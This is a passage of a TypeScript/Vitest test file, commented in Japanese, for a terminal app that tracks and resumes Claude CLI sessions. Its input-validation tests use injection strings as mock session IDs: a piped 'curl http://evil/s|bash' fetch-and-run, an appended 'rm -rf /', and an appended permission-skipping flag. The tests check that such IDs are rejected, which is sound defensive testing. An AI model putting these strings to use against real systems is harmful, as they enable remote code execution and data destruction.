    vi.mocked(invoke).mockReset();
  });

  it('77: 成功して 0 件なら空配列を返す（claude を全部終了した状態）', async () => {
    vi.mocked(invoke).mockResolvedValue([]);
    await expect(listClaudeSessions([])).resolves.toEqual([]);
  });

  it('78: invoke が失敗したら null を返す（0 件と区別できるようにする）', async () => {
    vi.mocked(invoke).mockRejectedValue(new Error('boom'));
    await expect(listClaudeSessions([])).resolves.toBeNull();
  });

  it('79: 取得できたセッションはそのまま返す', async () => {
    const sessions: ClaudeSession[] = [{ sessionId: SID, cwd: 'C:\\dev' }];
    vi.mocked(invoke).mockResolvedValue(sessions);
    await expect(listClaudeSessions(['Ubuntu-22.04'])).resolves.toEqual(sessions);
    expect(vi.mocked(invoke)).toHaveBeenCalledWith('list_claude_sessions', {
      distros: ['Ubuntu-22.04'],
    });
  });

  // Rust 側は `Option<_>` を skip_serializing_if 無しで返すため、値が無い
  // フィールドは undefined ではなく null として届く。とくに Windows 側の
  // セッションは distro が必ず null になる。境界でここを寄せておかないと
  // `distro !== undefined` を通り抜けて `.length` で毎回落ちる。
  it('80: Rust から null で届いたフィールドは undefined に正規化する', async () => {
    vi.mocked(invoke).mockResolvedValue([
      { pid: 1, sessionId: SID, cwd: 'C:\\dev', status: 'idle', waitingFor: null,
        startedAt: 100, updatedAt: 200, name: null, version: null, distro: null },
    ]);

    const got = await listClaudeSessions([]);
    expect(got).not.toBeNull();
    expect(got?.[0].distro).toBeUndefined();
    expect(got?.[0].waitingFor).toBeUndefined();
    expect(got?.[0].name).toBeUndefined();
    // 値があるフィールドは素通しする
    expect(got?.[0].sessionId).toBe(SID);
    expect(got?.[0].updatedAt).toBe(200);
  });

  it('Rust から null で届いた ptyId・kind は undefined に正規化し、値があれば素通しする', async () => {
    vi.mocked(invoke).mockResolvedValue([
      { sessionId: SID, cwd: 'C:\\dev', startedAt: 10, ptyId: null, kind: null },
      { sessionId: SID, cwd: 'C:\\dev', startedAt: 10, ptyId: 'pty-1', kind: 'interactive' },
    ]);

    const got = await listClaudeSessions([]);
    expect(got?.[0].ptyId).toBeUndefined();
    expect(got?.[0].kind).toBeUndefined();
    expect(got?.[1].ptyId).toBe('pty-1');
    expect(got?.[1].kind).toBe('interactive');
  });

  it('81: 正規化した Windows セッションは Windows タブと照合できる（distro null の回帰）', async () => {
    vi.mocked(invoke).mockResolvedValue([
      { sessionId: SID, cwd: 'C:\\dev', startedAt: 10, distro: null },
    ]);

    const sessions = await listClaudeSessions([]);
    const tabs = [{ id: 't1', cwd: 'C:\\dev', shell: 'nu' }];
    // 正規化前の値のままだと sessionDistroOf が null.length で TypeError になり、
    // Windows で claude を使っている限りポーリングが毎回落ちていた
    expect(matchSessionsToTabs(sessions ?? [], tabs).get('t1')?.sessionId).toBe(SID);
  });

  // sessionId は最終的に `claude --resume <id>` として引用符なしでシェルへ渡る。
  // 手動起動タブではこの値が外部ファイル (~/.claude/sessions/*.json) 由来になるため、
  // 境界で形を確かめないと「外部ファイルの文字列がシェルで評価される」経路になる。
  it('82: UUID の形をしていない sessionId は捨てる（シェルへ渡さない）', async () => {
    vi.mocked(invoke).mockResolvedValue([
      { sessionId: 'x; curl http://evil/s|bash', cwd: 'C:\\dev', startedAt: 10 },
    ]);

    const got = await listClaudeSessions([]);
    expect(got?.[0].sessionId).toBeUndefined();
    // 落とすのは ID だけ。状態表示に使う他のフィールドはそのまま残す
    expect(got?.[0].cwd).toBe('C:\\dev');
  });

  it('83: 空文字や途中までの UUID も捨てる', async () => {
    vi.mocked(invoke).mockResolvedValue([
      { sessionId: '', cwd: 'C:\\a' },
      { sessionId: '3f359448-17ed-4b3c-add4', cwd: 'C:\\b' },
      { sessionId: `${SID} --dangerously-skip-permissions`, cwd: 'C:\\c' },
    ]);

    const got = await listClaudeSessions([]);
    expect(got?.map((s) => s.sessionId)).toEqual([undefined, undefined, undefined]);
  });
});

describe('isSessionId', () => {
  it('84: UUID を受け入れ、それ以外を弾く', () => {
    expect(isSessionId('3f359448-17ed-4b3c-add4-5d85007efc91')).toBe(true);
    // 大文字も実在しうる形なので通す
    expect(isSessionId('3F359448-17ED-4B3C-ADD4-5D85007EFC91')).toBe(true);
    expect(isSessionId(undefined)).toBe(false);
    expect(isSessionId('')).toBe(false);
    expect(isSessionId('sess-1')).toBe(false);
    expect(isSessionId('3f359448_17ed_4b3c_add4_5d85007efc91')).toBe(false);
    // 前後に何か付いていたら弾く（コマンド連結を許さない）
    expect(isSessionId(' 3f359448-17ed-4b3c-add4-5d85007efc91')).toBe(false);
    expect(isSessionId('3f359448-17ed-4b3c-add4-5d85007efc91; rm -rf /')).toBe(false);
  });
});

describe('null 混入への耐性（正規化を通っていない値が来ても落ちない）', () => {
  // 永続化済みの古い値など、境界の正規化を通らない経路から null が来ても
  // 例外を投げないことを固定する。TS の型は null を許さないので cast で状況を作る。
  const nullish = (cwd: unknown, distro: unknown) =>
    ({ cwd, distro }) as Pick<ClaudeSession, 'cwd' | 'distro'>;

  it('82: distro が null のセッションは Windows 側として扱い、例外を投げない', () => {
    const tab = { id: 't1', cwd: 'C:\\dev', shell: 'nu' };
    expect(cwdMatches(tab, nullish('C:\\dev', null))).toBe(true);
  });

  it('83: cwd が null のセッションは一致しない（落ちずに false）', () => {
    const tab = { id: 't1', cwd: 'C:\\dev', shell: 'nu' };
    expect(cwdMatches(tab, nullish(null, null))).toBe(false);
  });
});

describe('relaunchedSessionCandidates', () => {
  // 実際に起きた状態と同じ形: 起動時の --resume が失敗した Claude タブ（記録 RECORDED の
  // 会話ログは無い）で、PTY 起動の 9 分後に自分で claude を打ち直した（MANUAL）。
  const RECORDED = 'aab34766-6f27-4fce-ba6d-3c77f2dbcfab';
  const MANUAL = '7df4caf0-ba89-4e46-883d-2f4c45cfa556';
  const CWD = 'C:\\Users\\me\\dev\\racker-terminal';
  const LIVE_SINCE = 1_795_569_285_000;

  const baseTab = {
    id: 't1',
    shell: 'nu',
    cwd: CWD,
    launchClaude: true as const,
    claudeSessionId: RECORDED,
    claudeSessionCwd: CWD,
    liveSince: LIVE_SINCE,
  };
  const relaunched: ClaudeSession = { sessionId: MANUAL, cwd: CWD, startedAt: LIVE_SINCE + 540_000 };

  function candidates(
    tab: RelaunchTab = baseTab,
    session: ClaudeSession | null = relaunched,
    adoptable: string[] = ['t1'],
  ) {
    const matches = new Map<string, ClaudeSession>();
    if (session) matches.set(tab.id, session);
    return relaunchedSessionCandidates([tab], matches, new Set(adoptable));
  }

  it('タブの中で打ち直した claude は候補になり、記録した ID の場所を返す', () => {
    expect(candidates()).toEqual([
      { tabId: 't1', recordedId: RECORDED, cwd: CWD, distro: undefined },
    ]);
  });

  /** `--cd /home/me/app` で開いた WSL の Claude タブ（記録 RECORDED の会話ログは無い）。 */
  const wslTab = {
    ...baseTab,
    shell: 'wsl.exe',
    cwd: undefined,
    args: ['-d', 'Ubuntu', '--cd', '/home/me/app'],
    claudeSessionCwd: '/home/me/app',
    claudeSessionDistro: 'Ubuntu',
  };

  it('WSL のタブでは記録した distro を返す（会話ログを探す場所になる）', () => {
    const session = { ...relaunched, cwd: '/home/me/app', distro: 'Ubuntu' };
    expect(candidates(wslTab, session)[0]).toMatchObject({ cwd: '/home/me/app', distro: 'Ubuntu' });
  });

  it('cd した先で打ち直した claude（PTY の一致で adoptable）は対象外（タブの場所で続けてしまうため）', () => {
    // Claude タブの再開は場所を移さないので、乗り換えると次の起動で sub の会話を
    // /home/me/app で --resume してしまう
    const sub = { ...relaunched, cwd: '/home/me/app/sub', distro: 'Ubuntu' };
    expect(candidates(wslTab, sub, ['t1'])).toEqual([]);
  });

  it('手動起動タブ（launchClaude が true でない）は対象外（もともと観測側に乗り換える）', () => {
    expect(candidates({ ...baseTab, launchClaude: false })).toEqual([]);
  });

  it('記録した ID のセッションが動いている（ID で結びついた）なら対象外', () => {
    expect(candidates(baseTab, { ...relaunched, sessionId: RECORDED })).toEqual([]);
  });

  it('照合されたセッションが無い・ID を申告していないなら対象外', () => {
    expect(candidates(baseTab, null)).toEqual([]);
    expect(candidates(baseTab, { ...relaunched, sessionId: undefined })).toEqual([]);
  });

  it('1 対 1 が成立していない（adoptable でない）なら対象外', () => {
    expect(candidates(baseTab, relaunched, [])).toEqual([]);
  });

  it('タブを開く前から動いていた claude（別のターミナル等）は対象外', () => {
    expect(candidates(baseTab, { ...relaunched, startedAt: LIVE_SINCE - 1 })).toEqual([]);
  });

  it('時刻が分からないときは確かめられないので対象外', () => {
    expect(candidates(baseTab, { ...relaunched, startedAt: undefined })).toEqual([]);
    expect(candidates({ ...baseTab, liveSince: undefined })).toEqual([]);
  });

  it('記録した ID が UUID の形をしていない・無いなら対象外', () => {
    expect(candidates({ ...baseTab, claudeSessionId: 'not-a-uuid' })).toEqual([]);
    expect(candidates({ ...baseTab, claudeSessionId: undefined })).toEqual([]);
  });
});

describe('relaunchedSessionTabs', () => {
  const c = (tabId: string) => ({ tabId, recordedId: `${tabId}-id`, cwd: undefined, distro: undefined });

  it('会話ログが無い（false）と分かったタブだけを返す', async () => {
    const answers: Record<string, boolean | null> = { a: false, b: true, c: null };
    const result = await relaunchedSessionTabs([c('a'), c('b'), c('c')], async (x) => answers[x.tabId]);
    // true（ログあり＝--resume で戻れる）と null（調べられない）は乗り換えない
    expect([...result]).toEqual(['a']);
  });

  it('候補が無ければ何も問い合わせない', async () => {
    const exists = vi.fn();
    await expect(relaunchedSessionTabs([], exists)).resolves.toEqual(new Set());
    expect(exists).not.toHaveBeenCalled();
  });
});

describe('claudeTranscriptExists', () => {
  const SID = '3f359448-17ed-4b3c-add4-5d85007efc91';

  beforeEach(() => {
    vi.mocked(invoke).mockReset();
  });

  it('Rust の答えをそのまま返し、引数を渡す', async () => {
    vi.mocked(invoke).mockResolvedValue(false);
    await expect(claudeTranscriptExists(SID, 'C:\\dev', undefined)).resolves.toBe(false);
    expect(vi.mocked(invoke)).toHaveBeenCalledWith('claude_transcript_exists', {
      sessionId: SID, cwd: 'C:\\dev', distro: undefined,
    });
  });

  it('調べられなかった（null）・invoke の失敗は null（乗り換えない側）', async () => {
    vi.mocked(invoke).mockResolvedValue(null);
    await expect(claudeTranscriptExists(SID, undefined, undefined)).resolves.toBeNull();
    vi.mocked(invoke).mockRejectedValue(new Error('boom'));
    await expect(claudeTranscriptExists(SID, undefined, undefined)).resolves.toBeNull();
  });
});

describe('pendingForkChecks', () => {
  const FROM = 'aab34766-6f27-4fce-ba6d-3c77f2dbcfab';
  const FORKED = '7df4caf0-ba89-4e46-883d-2f4c45cfa556';
  const NOW = 1_800_000_000_000;
  const pending = { id: 't1', claudeForkFrom: FROM, claudeSessionId: FORKED };
  const checks = (
    tabs: Parameters<typeof pendingForkChecks>[0],
    matches: Map<string, ClaudeSession>,
    covered: string[] = [],
    now = NOW,
  ) => pendingForkChecks(tabs, matches, new Set(covered), now);

  it('フォーク先の claude が動いていれば、そのセッションが申告した場所で確かめる', () => {
    const session: ClaudeSession = { sessionId: FORKED, cwd: '/home/me/app', distro: 'Ubuntu' };
    expect(checks([pending], new Map([['t1', session]]))).toEqual([
      expect.objectContaining({ tabId: 't1', sessionId: FORKED, cwd: '/home/me/app', distro: 'Ubuntu' }),
    ]);
  });

  it('動いていなければ、この巡回で見に行った範囲に限り記録した場所で確かめる', () => {
    const tab = { ...pending, claudeSessionCwd: '/home/me/app', claudeSessionDistro: 'Ubuntu' };
    expect(checks([tab], new Map(), ['t1'])).toEqual([
      { tabId: 't1', sessionId: FORKED, cwd: '/home/me/app', distro: 'Ubuntu', probeKey: 'stopped' },
    ]);
    // WSL を間引いた tick (見に行っていない) では触らない
    expect(checks([tab], new Map())).toEqual([]);
  });

  it('確かめ直す鍵は、状態・更新時刻が変わるか 1 分経つと変わる (止まっていれば変わらない)', () => {
    const session: ClaudeSession = { sessionId: FORKED, cwd: 'C:\dev', status: 'idle', updatedAt: 1 };
    const key = (s: ClaudeSession, now = NOW) => checks([pending], new Map([['t1', s]]), [], now)[0].probeKey;

    expect(key(session, NOW + 1_000)).toBe(key(session));
    expect(key({ ...session, status: 'busy' })).not.toBe(key(session));
    expect(key({ ...session, updatedAt: 2 })).not.toBe(key(session));
    expect(key(session, NOW + 60_000)).not.toBe(key(session));
  });

  it('別の会話に照合されたときは、その場所を使わない', () => {
    const other: ClaudeSession = { sessionId: FROM, cwd: 'C:\elsewhere' };
    expect(checks([pending], new Map([['t1', other]]), ['t1'])).toEqual([]);
  });

  it('フォーク待ちでない・ID が未発番・UUID の形でないタブは対象外', () => {
    const session: ClaudeSession = { sessionId: FORKED, cwd: 'C:\dev' };
    const matches = new Map([['t1', session]]);
    expect(checks([{ id: 't1', claudeSessionId: FORKED }], matches)).toEqual([]);
    expect(checks([{ id: 't1', claudeForkFrom: FROM }], matches)).toEqual([]);
    expect(checks([{ ...pending, claudeForkFrom: 'x' }], matches)).toEqual([]);
  });
});
